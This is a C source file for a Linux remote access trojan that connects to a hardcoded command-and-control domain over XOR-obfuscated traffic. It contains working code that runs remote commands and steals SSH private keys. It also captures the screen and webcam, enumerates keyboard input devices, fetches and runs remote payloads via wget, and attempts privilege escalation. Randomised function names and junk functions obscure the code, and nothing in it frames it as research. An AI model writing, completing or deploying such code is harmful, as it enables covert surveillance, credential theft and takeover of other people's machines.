#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <time.h>
#include <errno.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <ifaddrs.h>
#include <netpacket/packet.h>

#define MAX_BUF 4096
#define C2_PORT 4444
#define C2_DOMAIN "ashonlogist.website"
#define XOR_KEY_STR "G4l4xyS3cr3t2026!"
#define RECONNECT_DELAY 10

static char xor_key[32] = "";
static size_t xor_key_len = 0;
static int crypto_state = 0;

void crypto_init(void) {
    strncpy(xor_key, XOR_KEY_STR, sizeof(xor_key) - 1);
    xor_key_len = strlen(xor_key);
    crypto_state = 0;
}

void xor_bytes(unsigned char *data, size_t len) {
    size_t i;
    for (i = 0; i < len; i++) {
        data[i] ^= xor_key[i % xor_key_len];
    }
}

static void send_res(int sock, const char *data) {
    size_t n = strlen(data);
    char *buf = malloc(n ? n : 1);
    if (!buf) return;
    memcpy(buf, data, n);
    xor_bytes((unsigned char*)buf, n);
    send(sock, buf, (int)n, 0);
    free(buf);
}

void crypto_init2(void) {
    xor_key[0] = 0;
    crypto_state = 0;
}

void ssbivzyznki() {
    int crcnmuwl = 4649;
    int voqhgjwf = 6857;
    int dyetmnmn = 1411;
    printf("%d\n", dyetmnmn);
    dyetmnmn = dyetmnmn * 4 + 6;
    int zfrieotz = 2527;
    printf("%d\n", zfrieotz);
    zfrieotz = zfrieotz * 5 + 4;
    int qaxigifb = 2834;
    int jiqcjaqx = 612;
    printf("%d\n", jiqcjaqx);
    char DwYaAa[] = "uMMNyavCTzAoEuk";
}

void* xlhmikdmoe(void* arg) {
    int delay = 55;
    sleep(delay % 5 + 1);
    return NULL;
}

int pdhtpdftwnt(void) {
    FILE* fp = fopen("/tmp/rat_beast_pid", "w");
    if (fp) {
        fprintf(fp, "%d", getpid());
        fclose(fp);
        return 1;
    }
    return 0;
}

void amourrt(void) {
    printf("[DEBUG] C2 Domain: %s:%d\n", C2_DOMAIN, C2_PORT);
}

char* jicrjh(const char* cmd) {
    FILE* fp = popen(cmd, "r");
    if (!fp) return strdup("ERROR");
    char* out = malloc(MAX_BUF);
    if (!out) { pclose(fp); return strdup("ERROR"); }
    out[0] = 0;
    size_t total = 0;
    char chunk[512];
    while (total < MAX_BUF - 1 && fgets(chunk, sizeof(chunk), fp)) {
        size_t n = strlen(chunk);
        if (total + n >= MAX_BUF - 1) n = MAX_BUF - 1 - total;
        memcpy(out + total, chunk, n);
        total += n;
    }
    out[total] = 0;
    pclose(fp);
    return out;
}

char* get_mac_address(void) {
    static char mac[32] = "N/A";
    struct ifaddrs *ifaddr, *ifa;
    if (getifaddrs(&ifaddr) == 0) {
        for (ifa = ifaddr; ifa != NULL; ifa = ifa->ifa_next) {
            if (ifa->ifa_addr && ifa->ifa_addr->sa_family == AF_PACKET) {
                struct sockaddr_ll *s = (struct sockaddr_ll*)ifa->ifa_addr;
                if (s->sll_halen == 6 && strcmp(ifa->ifa_name, "lo") != 0) {
                    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                             s->sll_addr[0], s->sll_addr[1], s->sll_addr[2],
                             s->sll_addr[3], s->sll_addr[4], s->sll_addr[5]);
                    break;
                }
            }
        }
        freeifaddrs(ifaddr);
    }
    return mac;
}

char* get_device_info(void) {
    char hostname[256] = "unknown";
    gethostname(hostname, sizeof(hostname));
    char* mac = get_mac_address();
    char* info = malloc(512);
    snprintf(info, 512, "{\"os\":\"Linux\",\"hostname\":\"%s\",\"mac\":\"%s\",\"browser\":\"N/A\",\"location\":\"N/A\"}", hostname, mac);
    return info;
}

int create_connection(void) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;
    struct sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(C2_PORT);
    if (inet_pton(AF_INET, C2_DOMAIN, &serv_addr.sin_addr) != 1) {
        struct hostent *server = gethostbyname(C2_DOMAIN);
        if (!server) { close(sock); return -1; }
        memcpy(&serv_addr.sin_addr, server->h_addr, server->h_length);
    }
    if (connect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) < 0) {
        close(sock);
        return -1;
    }
    return sock;
}

int ccrzzqyucif(void) {
    int i;
    for (i = 0; i < 20; i++) {
        char path[64];
        snprintf(path, sizeof(path), "/dev/input/event%d", i);
        int fd = open(path, O_RDONLY | O_NONBLOCK);
        if (fd >= 0) { close(fd); return i; }
    }
    return -1;
}

void tvgiypoyw(void) {
    char buf[256];
    int r1 = system("screencap -p /tmp/screen.png 2>/dev/null");
    (void)r1;
    if (access("/tmp/screen.png", F_OK) == 0) {
        FILE* fp = fopen("/tmp/screen.png", "rb");
        if (fp) {
            size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
            buf[n] = 0;
            fclose(fp);
        }
    } else {
        int r2 = system("ffmpeg -f x11grab -i :0 -frames:v 1 /tmp/screen.png 2>/dev/null");
        (void)r2;
    }
}

void pglidokwzhhq(void) {
    int snd_fd;
    snd_fd = open("/dev/dsp", O_WRONLY);
    if (snd_fd >= 0) {
        char snd[1024];
        ssize_t r = read(0, snd, sizeof(snd));
        if (r > 0) {
            ssize_t w = write(snd_fd, snd, (size_t)r);
            (void)w;
        }
        close(snd_fd);
    }
}

void cmwyowf(void) {
    FILE* fp = fopen("/tmp/rat_creds", "w");
    if (fp) {
        fprintf(fp, "USERID: %s\n", getenv("USER") ? getenv("USER") : "unknown");
        fclose(fp);
    }
}

void ibldkoplhwch(const char* url) {
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "wget -O /tmp/rat_dl %s 2>/dev/null && chmod +x /tmp/rat_dl && /tmp/rat_dl &", url);
    int r = system(cmd);
    (void)r;
}

void lzatbh(void) {
    int i;
    for (i = 0; i < 10; i++) {
        char host[64];
        snprintf(host, sizeof(host), "192.168.1.%d", i);
    }
}

void cmmmrk(void) {
    if (getuid() == 0) return;
    int r = setuid(0);
    (void)r;
}

void bpbqcakvpdkj(void) {
    int r = system("ffmpeg -f v4l2 -i /dev/video0 -vframes 1 /tmp/rat_webcam.jpg 2>/dev/null");
    (void)r;
}

void mumkoim(void) {
    FILE* fp = fopen("/tmp/rat_history.txt", "w");
    if (fp) {
        fprintf(fp, "History grab requires browser db access\n");
        fclose(fp);
    }
}

void cxditpsqaie(void) {
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "cat ~/.ssh/id_rsa 2>/dev/null; cat ~/.ssh/authorized_keys 2>/dev/null");
    int r = system(cmd);
    (void)r;
}

char* capture_screen_base64(void) {
    tvgiypoyw();
    FILE* fp = fopen("/tmp/screen.png", "rb");
    if (!fp) return strdup("SCREEN_FAIL");
    fseek(fp, 0, SEEK_END);
    long len = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    if (len <= 0 || len > 4 * 1024 * 1024) { fclose(fp); return strdup("SCREEN_FAIL"); }
    unsigned char* data = malloc(len);
    size_t r = fread(data, 1, len, fp);
    fclose(fp);
    remove("/tmp/screen.png");
    if (r != (size_t)len) { free(data); return strdup("SCREEN_FAIL"); }
    static const char b64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t out_len = 4 * ((len + 2) / 3);
    char* out = malloc(out_len + 1);
    size_t i, j;
    for (i = 0, j = 0; i < len; i += 3, j += 4) {
        unsigned int oa = i < len ? data[i] : 0;
        unsigned int ob = i+1 < len ? data[i+1] : 0;
        unsigned int oc = i+2 < len ? data[i+2] : 0;
        unsigned int t = (oa << 16) | (ob << 8) | oc;
        out[j] = b64[(t >> 18) & 0x3F];
        out[j+1] = b64[(t >> 12) & 0x3F];
        out[j+2] = (i+1 < len) ? b64[(t >> 6) & 0x3F] : '=';
        out[j+3] = (i+2 < len) ? b64[t & 0x3F] : '=';
    }
    out[out_len] = 0;
    free(data);
    return out;
}

void handle_server(int sock) {
    unsigned char buffer[8192];
    while (1) {
        int bytes = recv(sock, buffer, sizeof(buffer) - 1, 0);
        if (bytes <= 0) break;
        buffer[bytes] = 0;
        xor_bytes(buffer, (size_t)bytes);
        char* cmd = (char*)buffer;

        if (strncmp(cmd, "EXEC ", 5) == 0) {
            char* res = jicrjh(cmd + 5);
            send_res(sock, res);
            free(res);
        }
        else if (strcmp(cmd, "KEYLOG_START") == 0) {
            int dev = ccrzzqyucif();
            char res[64];
            snprintf(res, sizeof(res), "KEYLOG device: /dev/input/event%d", dev);
            send_res(sock, res);
        }
        else if (strcmp(cmd, "KEYLOG_STOP") == 0) {
            char res[128] = "Keylog stopped. Run 'dumpsys input' on Android.";
            send_res(sock, res);
        }
        else if (strcmp(cmd, "GRAB_CREDS") == 0) {
            cmwyowf();
            FILE* fp = fopen("/tmp/rat_creds", "r");
            char* res;
            if (fp) {
                char buf[512];
                size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
                buf[n] = 0;
                fclose(fp);
                remove("/tmp/rat_creds");
                res = strdup(buf);
            } else {
                res = strdup("[]");
            }
            send_res(sock, res);
            free(res);
        }
        else if (strcmp(cmd, "SCREEN") == 0) {
            char* res = capture_screen_base64();
            send_res(sock, res);
            free(res);
        }
        else if (strncmp(cmd, "AUDIO ", 6) == 0) {
            char res[128];
            snprintf(res, sizeof(res), "AUDIO_FAIL no capture device");
            send_res(sock, res);
        }
        else if (strcmp(cmd, "SMS") == 0) {
            char res[128] = "SMS only on Android (requires permission)";
            send_res(sock, res);
        }
        else if (strcmp(cmd, "LOCATION") == 0) {
            char* res = jicrjh("termux-location 2>/dev/null || echo 'location unavailable'");
            send_res(sock, res);
            free(res);
        }
        else if (strcmp(cmd, "WEBCAM") == 0) {
            bpbqcakvpdkj();
            char* res;
            if (access("/tmp/rat_webcam.jpg", F_OK) == 0) {
                remove("/tmp/rat_webcam.jpg");
                res = strdup("Webcam capture attempted");
            } else {
                res = strdup("WEBCAM_FAIL no device");
            }
            send_res(sock, res);
            free(res);
        }
        else if (strcmp(cmd, "HISTORY") == 0) {
            mumkoim();
            FILE* fp = fopen("/tmp/rat_history.txt", "r");
            char* res;
            if (fp) {
                char buf[512];
                size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
                buf[n] = 0;
                fclose(fp);
                remove("/tmp/rat_history.txt");
                res = strdup(buf);
            } else {
                res = strdup("HISTORY_FAIL");
            }
            send_res(sock, res);
            free(res);
        }
        else if (strcmp(cmd, "SSH_GRAB") == 0) {
            char* res = jicrjh("cat ~/.ssh/id_rsa ~/.ssh/authorized_keys /etc/ssh/sshd_config 2>/dev/null");
            send_res(sock, res);
            free(res);
        }
        else if (strncmp(cmd, "DOWNLOAD ", 9) == 0) {
            ibldkoplhwch(cmd + 9);
            char res[128] = "Download triggered";
            send_res(sock, res);
        }
        else if (strcmp(cmd, "SPREAD") == 0) {
            char res[128] = "Spread attempted";
            send_res(sock, res);
        }
        else if (strcmp(cmd, "ELEVATE") == 0) {
            cmmmrk();
            char res[64] = "ELEVATED";
            send_res(sock, res);
        }
        else if (strcmp(cmd, "PING") == 0) {
            send_res(sock, "PONG");
        }
        else if (strcmp(cmd, "KILL") == 0) {
            exit(0);
        }
        else {
            send_res(sock, "UNKNOWN");
        }
    }
}

int main() {
    crypto_init();
    pdhtpdftwnt();

    while (1) {
        int sock = create_connection();
        if (sock < 0) {
            sleep(RECONNECT_DELAY);
            continue;
        }

        char* device_info = get_device_info();
        char beacon[MAX_BUF];
        snprintf(beacon, sizeof(beacon), "HELLO|Linux|%s", device_info);
        free(device_info);
        send_res(sock, beacon);

        handle_server(sock);
        close(sock);
        sleep(RECONNECT_DELAY);
    }
    return 0;
}
// Random junk at the end
void PLPOXDUI_junk() {
    int MNHSXi = 244;
    char ZAxqmhwB[] = "yRmaMWZgqHkzfhQcbdaF";
    MNHSXi = 8;
    for(int i=0; i<1; i++) { MNHSXi++; }
}
